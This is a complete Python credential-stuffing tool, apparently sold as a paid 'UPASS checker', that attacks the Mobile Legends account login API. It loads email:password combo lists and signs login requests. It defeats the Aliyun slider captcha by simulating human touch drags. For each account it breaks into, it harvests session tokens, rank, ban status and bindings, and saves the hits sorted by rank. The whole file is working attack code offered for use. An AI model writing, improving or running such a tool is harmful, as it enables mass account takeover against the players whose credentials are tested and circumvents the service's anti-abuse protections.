import asyncio
import hashlib
import json
import math
import os
import sys
import time
import random
from collections import deque
from datetime import datetime
import concurrent.futures

from rich.console import Console
from rich.layout import Layout
from rich.live import Live
from rich.panel import Panel
from rich.table import Table
from rich.text import Text
from rich.align import Align
from rich import box

from cloakbrowser import launch_async
from info import get_player_info, DeviceManager

BASE = os.path.dirname(os.path.abspath(__file__))
OUTPUT_DIR = os.path.join(BASE, 'output')
os.makedirs(OUTPUT_DIR, exist_ok=True)

API_URL = 'https://accountmtapi.moba5v5.com/'
LOGIN_PAGE = 'https://mtacc.moba5v5.com/v3.0/inapp/login-new'
FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.moba5v5.com",
}

HEADLESS = True
NUM_CONTEXTS = 3
console = Console()

class LiveDashboard:
    def __init__(self, total):
        self.total = total
        self.checked = 0
        self.valid = 0
        self.invalid = 0
        self.waf = 0
        self.error = 0
        self.start_time = time.time()
        self.log_queue = deque(maxlen=8)
        self.recent_hits = deque(maxlen=8)
        
    def add_log(self, msg, style="white"):
        self.log_queue.append(f"[dim][{datetime.now().strftime('%H:%M:%S')}][/dim] [{style}]{msg}[/{style}]")

    def add_hit(self, email, role_id, level, rank):
        self.recent_hits.appendleft(f"[bold green]{email}[/bold green] | Role: {role_id} | Lv.{level} | {rank}")

    def update_stats(self, status):
        self.checked += 1
        if status == 'valid': self.valid += 1
        elif status == 'invalid': self.invalid += 1
        elif status == 'waf': self.waf += 1
        else: self.error += 1

    def render(self):
        el = max(time.time() - self.start_time, 0.001)
        speed = self.checked / el
        remaining = max(0, self.total - self.checked)
        eta = (remaining / speed) if speed > 0 else 0
        pct = (self.checked / self.total * 100) if self.total else 0
        
        header = Panel(
            Align.center("[bold magenta]✦ DRAKVEX UPASS CHECKER ✦[/bold magenta]\n[cyan]FIXED VERSION V1.1 | PAID VERSION[/cyan]"),
            box=box.ROUNDED, style="magenta"
        )

        stats_table = Table(show_header=False, box=None, padding=(0, 2))
        stats_table.add_column("Metric", style="cyan")
        stats_table.add_column("Value", style="bold white")
        stats_table.add_row("Total Combos", f"{self.total:,}")
        stats_table.add_row("Checked", f"{self.checked:,}")
        stats_table.add_row("Valid Hits", f"[bold green]{self.valid:,}[/bold green]")
        stats_table.add_row("Invalid", f"[bold red]{self.invalid:,}[/bold red]")
        stats_table.add_row("WAF Errors", f"[bold yellow]{self.waf:,}[/bold yellow]")
        stats_table.add_row("Other Errors", f"[dim]{self.error:,}[/dim]")
        stats_table.add_row("Speed", f"{speed:.2f} checks/sec")
        stats_table.add_row("ETA", f"{int(eta//60)}m {int(eta%60)}s")
        stats_panel = Panel(stats_table, title="[bold cyan]STATISTICS[/bold cyan]", border_style="cyan", box=box.ROUNDED)

        hits_text = "\n".join(self.recent_hits) if self.recent_hits else "[dim]Waiting for hits...[/dim]"
        hits_panel = Panel(Align.left(hits_text), title="[bold green]RECENT HITS[/bold green]", border_style="green", box=box.ROUNDED)

        log_text = "\n".join(self.log_queue) if self.log_queue else "[dim]Waiting for logs...[/dim]"
        log_panel = Panel(Align.left(log_text), title="[bold white]LIVE CONSOLE LOGS[/bold white]", border_style="white", box=box.ROUNDED)

        bar_width = 50
        filled = int(pct / 100 * bar_width)
        bar = f"[magenta]{'█' * filled}[/magenta][dim]{'░' * (bar_width - filled)}[/dim]"
        progress_panel = Panel(Align.center(f"{bar} {pct:5.1f}%"), border_style="magenta", box=box.ROUNDED)

        layout = Layout()
        layout.split_column(Layout(header, size=4), Layout(name="body", ratio=1), Layout(log_panel, size=10), Layout(progress_panel, size=3))
        layout["body"].split_row(Layout(stats_panel, ratio=1), Layout(hits_panel, ratio=1))
        return layout

def build_hit_panel(email, pw, guid, sess, info, status="SUCCESS"):
    if not info or info.get('status') != 'success':
        return Panel(f"[bold green]★ VALID HIT ({status})[/bold green] {email}:{pw} | [dim]Info: Fetching/Failed[/dim]", border_style="green")
    
    d = info.get('data', {})
    bi = d.get('basic_info', {})
    gi = d.get('game_info', {})
    ci = d.get('collector_info', {})
    sec = d.get('security_info', {})
    
    role_id = info.get('role_id', '?')
    zone_id = info.get('zone_id', '?')
    is_banned = info.get('banned', False)
    ban_reason = info.get('ban_info', {}).get('ban_reason', '')
    ban_status = f"[bold red]BANNED ({ban_reason})[/bold red]" if is_banned else "[bold green]CLEAN[/bold green]"
    
    binds = info.get('binds', {})
    bind_str = " | ".join([f"{k}: {v}" for k, v in binds.items()]) if binds else "None"
    
    table = Table(show_header=False, box=box.ROUNDED, border_style="green", padding=(0,1))
    table.add_column("Key", style="cyan", width=20)
    table.add_column("Value", style="white")
    
    table.add_row("USERNAME:PASS", f"[bold]{email}:{pw}[/bold]")
    table.add_row("NICKNAME", bi.get('nickname', 'Unknown'))
    table.add_row("ZONE", str(zone_id))
    table.add_row("ROLE", str(role_id))
    table.add_row("RANK", gi.get('current_rank', 'Unknown'))
    table.add_row("COLLECTORS", ci.get('collector_tier', 'No Tier'))
    table.add_row("BANNED STATUS", ban_status)
    table.add_row("V2L", sec.get('v2l_status', 'No'))
    table.add_row("UNCENSORED BINDINGS", bind_str)
    
    return Panel(table, title="[bold green]★ NEW VALID HIT ★[/bold green]", border_style="green")

def _md5(t): return hashlib.md5(t.encode()).hexdigest()

def _make_payload(email, password):
    h = _md5(password)
    p = {"account": email, "md5pwd": h, "country": "in"}
    s = _md5("&".join(f"{k}={v}" for k, v in sorted(p.items())) + "&op=new_login_pwd")
    return json.dumps({"op":"new_login_pwd","sign":s,"params":p,"lang":"en"})

def _dummy_payload():
    return _make_payload("waf_probe@example.com", "000000")

def classify(text):
    if not text or not text.strip().startswith('{'): return ('retry',{'message':f'not_json_{len(text or "")}b'})
    try: d=json.loads(text)
    except: return ('retry',{'message':'json_parse_fail'})
    code=d.get('code',-999)
    if code==0: return ('valid',d.get('data',{}))
    if code in (1005,3301,3302,1086,1087): return ('invalid',d)
    if code in (1013,-2): return ('waf',d)
    return ('error',d)

async def _touch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x":float(x),"y":float(y),"radiusX":6,"radiusY":6,"force":1,"id":1}]
    try: await cdp.send("Input.dispatchTouchEvent",{"type":etype,"touchPoints":pts})
    except: pass

async def _human_drag(page, ctx, sx, sy, dist):
    try:
        cdp = await ctx.new_cdp_session(page)
        pts = []
        x = 0.0
        ae = dist * random.uniform(0.28, 0.40)
        for i in range(2+int(random.random()*2)):
            x += random.uniform(3,7)*(1+i*0.6)
            if x > ae: x=ae; break
            pts.append({"x":x,"d":random.uniform(12,25)})
        nf = 4+int(random.random()*4)
        rem = dist-x
        for i in range(nf):
            step = rem/(nf-i)*random.uniform(0.8,1.2)
            if step<4 or x+step>=dist-1: break
            x+=step; pts.append({"x":x,"d":random.uniform(4,9)})
        pts.append({"x":dist+random.uniform(1.5,4),"d":random.uniform(12,22)})
        pts.append({"x":dist+random.uniform(-1,1),"d":random.uniform(10,18)})
        pts.append({"x":dist,"d":random.uniform(5,10)})
        await _touch(cdp,"touchStart",sx,sy)
        await asyncio.sleep(random.uniform(15,30)/1000)
        for p in pts:
            prog = min(p["x"]/dist,1.0) if dist>0 else 0
            wb = 2.6*math.sin(math.pi*prog)
            dy = wb*0.3 if p["x"]>=dist else wb*random.uniform(0.55,1.0)
            await _touch(cdp,"touchMove",sx+p["x"],sy+dy+random.uniform(-0.4,0.4))
            await asyncio.sleep(p["d"]/1000)
        await _touch(cdp,"touchEnd",sx+dist,sy,keep=True)
        return True
    except: return False

async def solve_waf(page, ctx):
    try: has = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except: has = False
    if not has: return True
    await asyncio.sleep(0.5)
    box = await page.evaluate("""()=>{
        const s=document.getElementById('aliyunCaptcha-sliding-slider');
        if(!s) return null;
        const r=s.getBoundingClientRect();
        const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
        const pr=w?w.getBoundingClientRect():r;
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
    }""")
    if not box: return False
    await _human_drag(page, ctx, box["x"]+box["w"]/2, box["y"]+box["h"]/2, box.get("mt", 280))
    await asyncio.sleep(2.5)

async def warm_context(page, ctx):
    try:
        await page.goto(LOGIN_PAGE, wait_until="networkidle", timeout=20000)
        await asyncio.sleep(2.0)
        await page.evaluate(f"()=>{{fetch('{API_URL}',{{method:'POST',credentials:'include',headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(_dummy_payload())}}}).catch(()=>{{}})}}")
        await asyncio.sleep(1.0)
        await solve_waf(page, ctx)
    except: pass

async def do_login(page, ctx, email, password):
    body = _make_payload(email, password)
    promise_js = f"fetch('{API_URL}',{{method:'POST',credentials:'include',headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(body)}}}).then(r=>r.text()).catch(e=>'FETCH_ERR:'+e);"
    
    async def inject_promise():
        try: await page.evaluate(f"()=>{{ window.__loginPromise = {promise_js} }}")
        except: pass

    await inject_promise()
    txt = ""; drag_attempt = 0
    
    for _ in range(15): 
        try:
            if not await page.evaluate("()=>!!window.__loginPromise"): await inject_promise()
            if await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')"):
                drag_attempt += 1
                if drag_attempt <= 3: await solve_waf(page, ctx); await asyncio.sleep(1.5)
                else:
                    try: await page.reload(wait_until="domcontentloaded"); await asyncio.sleep(1); await inject_promise()
                    except: pass
                    drag_attempt = 0; continue
        except: pass
        
        try:
            res = await page.evaluate("""async()=>{
                if(!window.__loginPromise) return '__PENDING__';
                const timeout = new Promise(r=>setTimeout(()=>r('__PENDING__'),100));
                return await Promise.race([window.__loginPromise, timeout]);
            }""")
            if res and res != '__PENDING__':
                txt = res; break
        except: pass
        await asyncio.sleep(1.0)
        
    try: await page.evaluate("()=>{delete window.__loginPromise}")
    except: pass
    if not txt: return ('error', {'message': 'timeout'})
    if txt.startswith('FETCH_ERR'): return ('error', {'message': txt[:40]})
    if txt.strip().startswith('{'): return classify(txt)
    return ('waf', {'message': 'HTML_WAF'})

def fetch_info(guid, sess, dm):
    try:
        return get_player_info(int(guid), sess, dm)
    except Exception:
        return None

def save_result_files(email, password, guid, sess, info):
    try:
        fl = f"USERNAME:PASS -> {email}:{password}\n"
        rank_str = "Unknown"
        collector_str = "No Tier"
        
        if info and info.get('status') == 'success':
            d = info['data']
            bi = d.get('basic_info', {})
            gi = d.get('game_info', {})
            ci = d.get('collector_info', {})
            sec = d.get('security_info', {})
            
            rank_str = gi.get('current_rank', 'Unknown')
            collector_str = ci.get('collector_tier', 'No Tier')
            is_banned = info.get('banned', False)
            ban_reason = info.get('ban_info', {}).get('ban_reason', '')
            ban_status = f"BANNED ({ban_reason})" if is_banned else "CLEAN"
            bind_str = " | ".join([f"{k}: {v}" for k, v in info.get('binds', {}).items()]) if info.get('binds') else "None"
            
            fl += f"  -NICKNAME: {bi.get('nickname')}\n"
            fl += f"  -ZONE: {info.get('zone_id')}\n"
            fl += f"  -ROLE: {info.get('role_id')}\n"
            fl += f"  -RANK: {rank_str}\n"
            fl += f"  -COLLECTORS: {collector_str}\n"
            fl += f"  -BANNED STATUS: {ban_status}\n"
            fl += f"  -V2L: {sec.get('v2l_status')}\n"
            fl += f"  -UNCENSORED BINDINGS: {bind_str}"
        else:
            fl += "  -INFO FETCH FAILED"
            
        with open(os.path.join(OUTPUT_DIR, 'valid.txt'), 'a', encoding='utf-8') as f: f.write(fl + '\n\n')
        
        if rank_str != "Unknown":
            rank_folder = os.path.join(OUTPUT_DIR, 'Ranks')
            os.makedirs(rank_folder, exist_ok=True)
            safe_rank = rank_str.split()[0]
            with open(os.path.join(rank_folder, f"{safe_rank}.txt"), 'a', encoding='utf-8') as f: f.write(fl + '\n\n')
            
        if collector_str != "No Tier":
            col_folder = os.path.join(OUTPUT_DIR, 'Collectors')
            os.makedirs(col_folder, exist_ok=True)
            safe_col = collector_str.split()[0]
            with open(os.path.join(col_folder, f"{safe_col}.txt"), 'a', encoding='utf-8') as f: f.write(fl + '\n\n')
        
        return f"SAVED: {email}"
    except Exception:
        return "SAVE ERROR"

async def login_worker(wid, combo_q, info_q, browser, dashboard, live, active_login_workers):
    ctx = None
    try:
        ctx = await browser.new_context(has_touch=True)
        page = await ctx.new_page()
        page.set_default_timeout(15000)
        await warm_context(page, ctx)
        
        while True:
            try: email, password = combo_q.get_nowait()
            except asyncio.QueueEmpty: break
                
            dashboard.add_log(f"Checking {email}", "yellow")
            status, data = await do_login(page, ctx, email, password)
            
            if status == 'valid':
                guid = data.get('guid',''); sess = data.get('session','')
                dashboard.add_log(f"VALID: {email}", "bold green"); dashboard.update_stats('valid')
                await info_q.put((email, password, guid, sess))
                
            elif status == 'invalid':
                dashboard.add_log(f"Invalid: {email}", "red"); dashboard.update_stats('invalid')
                with open(os.path.join(OUTPUT_DIR, 'invalid.txt'), 'a', encoding='utf-8') as f: f.write(f"{email}:{password}\n")
            else:
                dashboard.add_log(f"WAF/Error: {email}", "dim"); dashboard.update_stats(status)
                with open(os.path.join(OUTPUT_DIR, 'errors.txt'), 'a', encoding='utf-8') as f: f.write(f"{email}:{password} | {data.get('message','?')}\n")
                
            await asyncio.sleep(random.uniform(0.5, 1.0))
    except Exception as e:
        dashboard.add_log(f"Worker {wid} error: {str(e)[:30]}", "red")
    finally:
        if ctx: await ctx.close()
        active_login_workers[0] -= 1

async def info_worker(wid, info_q, combo_q, dashboard, live, executor, dm, active_login_workers):
    loop = asyncio.get_event_loop()
    while True:
        try:
            email, password, guid, sess = info_q.get_nowait()
        except asyncio.QueueEmpty:
            if active_login_workers[0] == 0 and combo_q.empty():
                break
            await asyncio.sleep(0.5)
            continue
            
        dashboard.add_log(f"Fetching Info: {email}", "cyan")
        info = await loop.run_in_executor(executor, fetch_info, guid, sess, dm)
        
        if info:
            bi = info['data']['basic_info']; gi = info['data']['game_info']
            dashboard.add_hit(email, info.get('role_id', '?'), bi.get('level','?'), gi.get('current_rank','?'))
            dashboard.add_log(f"Info OK: {email}", "green")
            live.console.print(build_hit_panel(email, password, guid, sess, info, status="FULL"))
            save_msg = save_result_files(email, password, guid, sess, info)
            dashboard.add_log(save_msg, "bold green" if "SAVED" in save_msg else "red")
        else:
            dashboard.add_log(f"Info FAILED: {email}", "red")
            save_result_files(email, password, guid, sess, None)

async def main():
    global HEADLESS, NUM_CONTEXTS
    os.system("cls" if os.name == "nt" else "clear")
    console.print("\n[bold magenta]✦ DRAKVEX UPASS CHECKER ✦[/bold magenta]\n")
    console.print("[cyan]FIXED VERSION V1.1 | PAID VERSION[/cyan]\n")
    
    combo_path = console.input("[cyan]❯[/cyan] Combo File [dim][combo.txt][/dim] : ").strip() or "combo.txt"
    if not os.path.exists(combo_path): 
        console.print(f"[red][!] File not found: {combo_path}[/red]")
        return
        
    try: NUM_CONTEXTS = int(console.input("[cyan]❯[/cyan] Contexts (1-10) [dim][3][/dim] : ").strip() or 3)
    except: NUM_CONTEXTS = 3
    
    HEADLESS = (console.input("[cyan]❯[/cyan] Headless (y/n) [dim][y][/dim] : ").strip().lower() or 'y') == 'y'
    
    combo_queue = asyncio.Queue()
    info_queue = asyncio.Queue()
    
    done_emails = set()
    for fname in ['valid.txt', 'invalid.txt', 'errors.txt']:
        fpath = os.path.join(OUTPUT_DIR, fname)
        if os.path.exists(fpath):
            with open(fpath, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    if line.startswith("USERNAME:PASS -> "): done_emails.add(line.split(" -> ")[1].split(":")[0].strip())
                    elif line.startswith("Login: "): done_emails.add(line.split(":", 1)[1].split(":")[0].strip())
                    elif ':' in line: done_emails.add(line.split(':', 1)[0].strip())
                    
    skipped = 0
    with open(combo_path, 'r', encoding='utf-8', errors='ignore') as f:
        for ln in f:
            if ':' in ln:
                a, b = ln.strip().split(':', 1)
                if a.strip() not in done_emails: combo_queue.put_nowait((a.strip(), b.strip()))
                else: skipped += 1
                
    console.print(f"\n[green][*] Loaded {combo_queue.qsize()} combos.[/green]")
    if skipped > 0: console.print(f"[yellow][*] Skipped {skipped} already checked accounts.[/yellow]")
    
    dm = DeviceManager('devices.txt')
    
    console.print(f"[green][*] Initializing Browser...[/green]")
    browser = await launch_async(headless=HEADLESS, humanize=True)
    
    executor = concurrent.futures.ThreadPoolExecutor(max_workers=5)
    active_login_workers = [NUM_CONTEXTS]
    
    dashboard = LiveDashboard(combo_queue.qsize())
    dashboard.add_log("Engine started.", "cyan")
    
    with Live(dashboard.render(), refresh_per_second=10, screen=False) as live:
        tasks = []
        for i in range(NUM_CONTEXTS):
            tasks.append(asyncio.create_task(login_worker(i, combo_queue, info_queue, browser, dashboard, live, active_login_workers)))
            
        for i in range(5):
            tasks.append(asyncio.create_task(info_worker(i, info_queue, combo_queue, dashboard, live, executor, dm, active_login_workers)))
            
        while any(not t.done() for t in tasks):
            live.update(dashboard.render())
            await asyncio.sleep(0.1)

    await browser.close()
    executor.shutdown(wait=False)
    console.print("\n[bold green][+] FINISHED. Check output folder.[/bold green]")

if __name__ == '__main__':
    try: asyncio.run(main())
    except KeyboardInterrupt: print("\n[-] Stopped by user.")
